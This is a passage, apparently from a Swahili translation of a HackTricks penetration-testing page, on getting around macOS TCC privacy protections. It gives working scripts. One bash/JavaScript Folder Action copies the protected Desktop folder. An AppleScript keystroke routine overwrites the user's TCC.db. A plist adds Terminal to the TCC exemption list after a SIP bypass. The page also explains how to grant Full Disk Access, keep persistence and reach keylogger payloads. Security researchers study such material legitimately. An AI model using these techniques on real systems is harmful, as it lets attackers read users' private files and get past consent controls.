Hali hiyo hiyo hutokea kwa **programu ya Script Editor,** inaweza kudhibiti Finder, lakini kwa kutumia AppleScript huwezi kuilazimisha itekeleze script.

### <span class="translation-source-anchor" id="automation-se-to-some-tcc"></span>Automation (SE) kufikia baadhi ya maeneo ya TCC

**System Events inaweza kuunda Folder Actions, na Folder Actions zinaweza kufikia baadhi ya folda zinazolindwa na TCC** (Desktop, Documents & Downloads), kwa hivyo script kama ifuatayo inaweza kutumika kutumia vibaya tabia hii:

```bash
# Create script to execute with the action
cat > "/tmp/script.js" <<EOD
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("cp -r $HOME/Desktop /tmp/desktop");
EOD

osacompile -l JavaScript -o "$HOME/Library/Scripts/Folder Action Scripts/script.scpt" "/tmp/script.js"

# Create folder action with System Events in "$HOME/Desktop"
osascript <<EOD
tell application "System Events"
    -- Ensure Folder Actions are enabled
    set folder actions enabled to true

    -- Define the path to the folder and the script
    set homeFolder to path to home folder as text
    set folderPath to homeFolder & "Desktop"
    set scriptPath to homeFolder & "Library:Scripts:Folder Action Scripts:script.scpt"

    -- Create or get the Folder Action for the Desktop
    if not (exists folder action folderPath) then
        make new folder action at end of folder actions with properties {name:folderPath, path:folderPath}
    end if
    set myFolderAction to folder action folderPath

    -- Attach the script to the Folder Action
    if not (exists script scriptPath of myFolderAction) then
        make new script at end of scripts of myFolderAction with properties {name:scriptPath, path:scriptPath}
    end if

    -- Enable the Folder Action and the script
    enable myFolderAction
end tell
EOD

# File operations in the folder should trigger the Folder Action
touch "$HOME/Desktop/file"
rm "$HOME/Desktop/file"
```

### <span class="translation-source-anchor" id="automation-se--accessibility-to-fda"></span>Automation (SE) + Accessibility kwa FDA

Automation kwenye **`System Events`** + Accessibility (kwa kutumia `kTCCServicePostEvent` na `kTCCServiceAccessibility`) huruhusu kutuma **mibonyezo ya vitufe kwa michakato**. Kwa njia hii, unaweza kutumia Finder kubadilisha TCC.db ya mtumiaji au kuipa programu yoyote FDA (ingawa huenda nenosiri likaombwa kufanya hivyo).

Mfano wa Finder kuandika upya TCC.db ya mtumiaji:

```applescript
-- store the TCC.db file to copy in /tmp
osascript <<EOF
tell application "System Events"
    -- Open Finder
    tell application "Finder" to activate

    -- Open the /tmp directory
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke "/tmp"
    delay 1
    keystroke return
    delay 1

    -- Select and copy the file
    keystroke "TCC.db"
    delay 1
    keystroke "c" using {command down}
    delay 1

    -- Resolve $HOME environment variable
    set homePath to system attribute "HOME"

    -- Navigate to the Desktop directory under $HOME
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke homePath & "/Library/Application Support/com.apple.TCC"
    delay 1
    keystroke return
    delay 1

    -- Check if the file exists in the destination and delete if it does (need to send keystorke code: https://macbiblioblog.blogspot.com/2014/12/key-codes-for-function-and-special-keys.html)
    keystroke "TCC.db"
    delay 1
    keystroke return
    delay 1
    key code 51 using {command down}
    delay 1

    -- Paste the file
    keystroke "v" using {command down}
end tell
EOF
```

### <span class="translation-source-anchor" id="ktccserviceaccessibility-to-fda"></span>`kTCCServiceAccessibility` hadi FDA\*

Angalia ukurasa huu kwa baadhi ya [**payload za kutumia vibaya ruhusa za Accessibility**](macos-tcc-payloads.md#accessibility) ili kufanya privesc hadi FDA\* au kuendesha keylogger, kwa mfano.

### <span class="translation-source-anchor" id="endpoint-security-client-to-fda"></span>**Endpoint Security Client hadi FDA**

Ikiwa una **`kTCCServiceEndpointSecurityClient`**, una FDA. Mwisho.

### <span class="translation-source-anchor" id="system-policy-sysadmin-file-to-fda"></span>System Policy SysAdmin File hadi FDA

**`kTCCServiceSystemPolicySysAdminFiles`** inaruhusu **kubadilisha** sifa ya **`NFSHomeDirectory`** ya mtumiaji, jambo linalobadilisha folda yake ya nyumbani na hivyo kuruhusu **kukwepa TCC**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="user-tcc-db-to-fda"></span>User TCC DB hadi FDA

Ukipata **ruhusa za kuandika** kwenye hifadhidata ya **TCC ya mtumiaji**, **huwezi** kujipa ruhusa za **`FDA`**; ni hifadhidata iliyo kwenye mfumo pekee inayoweza kutoa ruhusa hizo.

Lakini **unaweza** kujipa **`Automation rights to Finder`**, na kutumia vibaya mbinu iliyotangulia ili kupandisha upendeleo hadi FDA\*.

### <span class="translation-source-anchor" id="fda-to-tcc-permissions"></span>**FDA hadi ruhusa za TCC**

Jina la **Full Disk Access** katika TCC ni **`kTCCServiceSystemPolicyAllFiles`**

Sidhani kama huku ni kupandisha upendeleo kwa kweli, lakini huenda ukaona kunafaa: Ikiwa unadhibiti programu yenye FDA, unaweza **kubadilisha hifadhidata ya TCC ya watumiaji na kujipa ufikiaji wowote**. Hii inaweza kuwa muhimu kama mbinu ya kudumisha ufikiaji iwapo unaweza kupoteza ruhusa zako za FDA.

### <span class="translation-source-anchor" id="sip-bypass-to-tcc-bypass"></span>**Kukwepa SIP ili kukwepa TCC**

**Hifadhidata ya TCC** ya mfumo inalindwa na **SIP**; ndiyo sababu michakato iliyo na **entitlements zilizoonyeshwa pekee ndiyo itaweza kuibadilisha**. Kwa hiyo, mshambuliaji akipata njia ya **kukwepa SIP** kwa **faili** (akaweza kubadilisha faili iliyowekewa vizuizi na SIP), ataweza:

- **Kuondoa ulinzi** wa hifadhidata ya TCC, na kujipa ruhusa zote za TCC. Kwa mfano, anaweza kutumia vibaya mojawapo ya faili hizi:
  - Hifadhidata ya TCC ya mfumo
  - REG.db
  - MDMOverrides.plist

Hata hivyo, kuna njia nyingine ya kutumia **kukwepa SIP ili kukwepa TCC**: faili `/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist` ni orodha ya programu zinazoruhusiwa ambazo zinahitaji msamaha wa TCC. Kwa hiyo, mshambuliaji akiweza **kuondoa ulinzi wa SIP** kwenye faili hii na kuongeza **programu yake mwenyewe**, programu hiyo itaweza kukwepa TCC.\
Kwa mfano, ili kuongeza terminal:

```bash
# Get needed info
codesign -d -r- /System/Applications/Utilities/Terminal.app
```

AllowApplicationsList.plist:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Services</key>
	<dict>
		<key>SystemPolicyAllFiles</key>
		<array>
			<dict>
				<key>CodeRequirement</key>
				<string>identifier &quot;com.apple.Terminal&quot; and anchor apple</string>
				<key>IdentifierType</key>
				<string>bundleID</string>
				<key>Identifier</key>
				<string>com.apple.Terminal</string>
			</dict>
		</array>
	</dict>
</dict>
</plist>
```

### <span class="translation-source-anchor" id="tcc-bypasses"></span>Njia za Kukwepa TCC


{{#ref}}
macos-tcc-bypasses/
{{#endref}}



## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Uchunguzi wa kina wa macOS TCC.db - Blogu ya Rainforest QA](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)
- [2] [maclTrack.command - script ya kufuatilia com.apple.macl (Gist ya brunerd)](https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command)
- [3] [Kufuatilia na Kushughulikia com.apple.macl](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)
- [4] [Kukwepa Ulinzi wa Faragha ya Mtumiaji wa macOS TCC kwa Bahati Mbaya na kwa Kukusudia](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [5] [Kubadilisha saraka ya nyumbani na kukwepa TCC, yaani CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [6] [SQL Injection katika TCC: na kwa nini (huenda) haikuwa hatari ya usalama (wakati huu)](https://wts.dev/posts/tcc-sql-injection/)
- [7] [Mahali pa TCC.db na Upatikanaji Wake kwenye macOS](https://www.tccparser.com/en/blog/tcc-db-location-acquisition)
- [8] [Kusanidi macOS App Sandbox](https://developer.apple.com/documentation/xcode/configuring-the-macos-app-sandbox)
- [9] [Ruhusa ya kamera](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.device.camera)
- [10] [Mipangilio ya payload ya usimamizi wa vifaa ya Privacy Preferences Policy Control kwa vifaa vya Apple](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [11] [Kuchambua uvamizi wa macOS kutoka chambo hadi kufanikiwa kuingia](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)

{{#include ../../../../banners/hacktricks-training.md}}
